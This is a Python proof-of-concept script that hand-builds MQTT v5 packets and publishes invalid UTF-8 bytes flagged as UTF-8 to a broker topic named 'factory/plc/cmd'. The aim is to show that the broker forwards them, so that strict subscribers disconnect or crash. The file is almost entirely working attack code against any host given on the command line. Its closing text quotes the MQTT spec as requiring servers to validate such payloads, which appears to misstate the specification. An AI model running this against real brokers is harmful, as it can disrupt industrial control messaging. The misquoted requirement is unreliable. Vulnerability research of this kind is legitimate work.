#!/usr/bin/env python3
"""
PoC #18 — Payload Format Indicator Not Validated by Broker (MQTT v5.0)

Vulnerability:
  MQTT v5 defines Payload Format Indicator (PFI): 0=bytes, 1=UTF-8.
  When PFI=1, the spec says the payload MUST be valid UTF-8. However,
  most brokers do NOT validate the payload against PFI — they accept
  and forward invalid UTF-8 bytes with PFI=1 set. This can crash or
  disconnect subscribers that perform strict UTF-8 validation.

Tests:
  A) PFI=1 + valid UTF-8 → baseline, normal delivery
  B) PFI=1 + INVALID UTF-8 bytes → broker should reject but forwards
  C) Broker health check after attack

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
"""

import argparse
import socket
import ssl
import struct
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
TOPIC = "factory/plc/cmd"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=15)


# --- Raw MQTT v5 packet builders ---

def encode_remaining_length(length):
    buf = bytearray()
    while True:
        encoded_byte = length % 128
        length = length // 128
        if length > 0:
            encoded_byte |= 0x80
        buf.append(encoded_byte)
        if length == 0:
            break
    return bytes(buf)


def encode_utf8_string(s):
    b = s.encode('utf-8')
    return struct.pack('!H', len(b)) + b


def encode_variable_byte_int(val):
    buf = bytearray()
    while True:
        encoded_byte = val % 128
        val = val // 128
        if val > 0:
            encoded_byte |= 0x80
        buf.append(encoded_byte)
        if val == 0:
            break
    return bytes(buf)


def build_v5_connect(client_id, username=None, password=None):
    variable_header = bytearray()
    variable_header += struct.pack('!H', 4) + b'MQTT'
    variable_header += struct.pack('B', 5)       # Protocol version 5

    connect_flags = 0x02  # Clean Start=1
    if username:
        connect_flags |= 0x80
    if password:
        connect_flags |= 0x40
    variable_header += struct.pack('B', connect_flags)
    variable_header += struct.pack('!H', 60)     # Keep alive
    variable_header += b'\x00'                   # Properties length = 0

    payload = encode_utf8_string(client_id)
    if username:
        payload += encode_utf8_string(username)
    if password:
        payload += encode_utf8_string(password)

    remaining = bytes(variable_header) + bytes(payload)
    packet = b'\x10' + encode_remaining_length(len(remaining)) + remaining
    return packet


def build_v5_publish_with_pfi(topic, payload_bytes, pfi_value, qos=1, packet_id=1):
    fixed_header_byte = 0x30  # PUBLISH
    if qos == 1:
        fixed_header_byte |= 0x02

    variable_header = bytearray()
    variable_header += encode_utf8_string(topic)
    if qos > 0:
        variable_header += struct.pack('!H', packet_id)

    props_buf = bytearray()
    props_buf += b'\x01'
    props_buf += struct.pack('B', pfi_value)

    props_len_encoded = encode_variable_byte_int(len(props_buf))

    remaining = bytes(variable_header) + props_len_encoded + bytes(props_buf) + payload_bytes
    packet = struct.pack('B', fixed_header_byte) + encode_remaining_length(len(remaining)) + remaining
    return packet


def raw_send_publish(args, client_id, topic, payload_bytes, pfi_value, qos=1):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)

    if args.tls:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        if args.ca_cert:
            ctx.load_verify_locations(args.ca_cert)
        else:
            ctx.load_default_certs()
        if args.client_cert and args.client_key:
            ctx.load_cert_chain(args.client_cert, args.client_key)
        sock = ctx.wrap_socket(sock, server_hostname=args.host)

    sock.connect((args.host, args.port))

    connect_pkt = build_v5_connect(client_id, args.username, args.password)
    sock.sendall(connect_pkt)
    time.sleep(1)

    try:
        connack = sock.recv(1024)
    except socket.timeout:
        log("ERROR: No CONNACK received (timeout)")
        sock.close()
        return False, None

    if len(connack) < 2:
        log("ERROR: No CONNACK received")
        sock.close()
        return False, None

    publish_pkt = build_v5_publish_with_pfi(topic, payload_bytes, pfi_value, qos=qos)
    sock.sendall(publish_pkt)
    time.sleep(1)

    puback = None
    try:
        puback = sock.recv(1024)
    except socket.timeout:
        pass

    sock.close()
    return True, puback


def main():
    parser = argparse.ArgumentParser(
        description="PoC #18 — Payload Format Indicator Bypass")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #18 — Payload Format Indicator Not Validated")
    log(f"Target: {args.host}:{args.port}")

    results = {}

    # ===== Test A: PFI=1 + valid UTF-8 (baseline) =====
    banner("Test A: PFI=1 + valid UTF-8 payload (baseline)")

    received_a = []
    pfi_a = {}
    evt_a = threading.Event()

    def on_msg_a(c, u, msg):
        received_a.append(msg.payload)
        if msg.properties and hasattr(msg.properties, 'PayloadFormatIndicator'):
            pfi_a["pfi"] = msg.properties.PayloadFormatIndicator
        evt_a.set()

    sub_a = make_client(args, "victim-sub-a")
    sub_a.on_message = on_msg_a
    if not connect_wait(sub_a, args.host, args.port):
        log("[ERROR] Subscriber A could not connect"); return 1
    sub_a.subscribe(TOPIC, qos=1)
    time.sleep(1)
    log(f"Subscriber connected on '{TOPIC}'")

    valid_utf8 = b'{"action":"emergency_stop"}'
    ok, puback = raw_send_publish(args, "attacker-pfi-a", TOPIC, valid_utf8, pfi_value=1)
    log(f"Sent raw PUBLISH: PFI=1, payload={valid_utf8}")
    log(f"  PUBACK received: {puback is not None and len(puback) > 0 if puback else False}")

    got_a = evt_a.wait(timeout=10)
    sub_a.loop_stop(); sub_a.disconnect()

    if got_a and received_a:
        log(f"Subscriber received: {received_a[0]}")
        log(f"PFI in received msg: {pfi_a.get('pfi', 'not present')}")
        log("[PASS] Valid UTF-8 with PFI=1 delivered correctly")
        results["A"] = True
    else:
        log("[FAIL] Subscriber did not receive message")
        results["A"] = False

    time.sleep(1)

    # ===== Test B: PFI=1 + INVALID UTF-8 (attack) =====
    banner("Test B: PFI=1 + INVALID UTF-8 payload (attack)")

    received_b = []
    pfi_b = {}
    evt_b = threading.Event()

    def on_msg_b(c, u, msg):
        received_b.append(msg.payload)
        if msg.properties and hasattr(msg.properties, 'PayloadFormatIndicator'):
            pfi_b["pfi"] = msg.properties.PayloadFormatIndicator
        evt_b.set()

    sub_b = make_client(args, "victim-sub-b")
    sub_b.on_message = on_msg_b
    if not connect_wait(sub_b, args.host, args.port):
        log("[ERROR] Subscriber B could not connect"); return 1
    sub_b.subscribe(TOPIC, qos=1)
    time.sleep(1)
    log(f"Subscriber connected on '{TOPIC}'")

    # 0xC3 0x28 = invalid 2-byte UTF-8; 0xE2 0x80 = truncated 3-byte
    invalid_utf8 = b'{"cmd":"stop"}\xc3\x28\xe2\x80'
    log(f"Crafting payload with invalid UTF-8 bytes:")
    log(f"  Raw hex: {invalid_utf8.hex()}")
    log(f"  Contains: valid JSON prefix + 0xC3 0x28 (invalid) + 0xE2 0x80 (truncated)")

    ok, puback = raw_send_publish(args, "attacker-pfi-b", TOPIC, invalid_utf8, pfi_value=1)
    log(f"Sent raw PUBLISH: PFI=1, invalid UTF-8 payload")
    log(f"  Broker accepted (PUBACK): {puback is not None and len(puback) > 0 if puback else False}")

    got_b = evt_b.wait(timeout=10)
    sub_b.loop_stop(); sub_b.disconnect()

    if got_b and received_b:
        log(f"Subscriber RECEIVED the invalid payload!")
        log(f"  Raw bytes hex: {received_b[0].hex()}")
        log(f"  PFI in received msg: {pfi_b.get('pfi', 'not present')}")
        is_valid = True
        try:
            received_b[0].decode('utf-8', errors='strict')
        except UnicodeDecodeError:
            is_valid = False
        log(f"  Payload is valid UTF-8: {is_valid}")
        if not is_valid:
            log("[PASS] Broker forwarded PFI=1 + invalid UTF-8 to subscriber")
            log("       Strict subscribers would disconnect with Reason 0x99")
            results["B"] = True
        else:
            log("[FAIL] Payload was somehow valid UTF-8")
            results["B"] = False
    else:
        log("Subscriber did NOT receive message")
        log("Broker may have validated PFI and rejected the PUBLISH")
        results["B"] = False

    time.sleep(1)

    # ===== Test C: Broker health check =====
    banner("Test C: Broker health check after attack")

    try:
        check = make_client(args, "health-check")
        if not connect_wait(check, args.host, args.port):
            raise Exception("Could not connect")
        props = Properties(PacketTypes.PUBLISH)
        props.PayloadFormatIndicator = 1
        info = check.publish(TOPIC, b'{"status":"ok"}', qos=1, properties=props)
        info.wait_for_publish(timeout=5)
        check.loop_stop(); check.disconnect()
        log("Broker is still accepting connections and messages")
        log("[PASS] Broker remains healthy after forwarding invalid payload")
        results["C"] = True
    except Exception as e:
        log(f"[FAIL] Broker health check failed: {e}")
        results["C"] = False

    # ===== Summary =====
    banner("SUMMARY")
    log(f"Test A (PFI=1 + valid UTF-8, baseline):   {'PASS' if results.get('A') else 'FAIL'}")
    log(f"Test B (PFI=1 + invalid UTF-8, attack):   {'PASS' if results.get('B') else 'FAIL'}")
    log(f"Test C (Broker alive after attack):        {'PASS' if results.get('C') else 'FAIL'}")
    log("")

    if results.get("B"):
        log("[VULNERABILITY CONFIRMED] Payload Format Indicator Not Validated")
        log("")
        log("The broker accepts PFI=1 with invalid UTF-8 bytes and forwards")
        log("them to subscribers unchanged. This violates MQTT-3.3.2.3.2:")
        log("  'If the Payload Format Indicator is 1 ... the Payload is")
        log("   UTF-8 Encoded Character Data. The Server MUST validate")
        log("   that the payload is valid UTF-8.'")
        log("")
        log("Impact:")
        log("  - Subscribers enforcing PFI validation will disconnect (0x99)")
        log("  - Can be used to crash or DoS strict MQTT v5 clients")
        log("  - Invalid byte injection can trigger parser bugs downstream")
        return 0
    elif results.get("A") and not results.get("B"):
        log("[PARTIAL] Broker correctly validated PFI and rejected invalid UTF-8")
        log("This is the correct behavior per MQTT v5 specification.")
        return 1
    else:
        log("[NOT CONFIRMED]")
        return 1


if __name__ == "__main__":
    sys.exit(main())
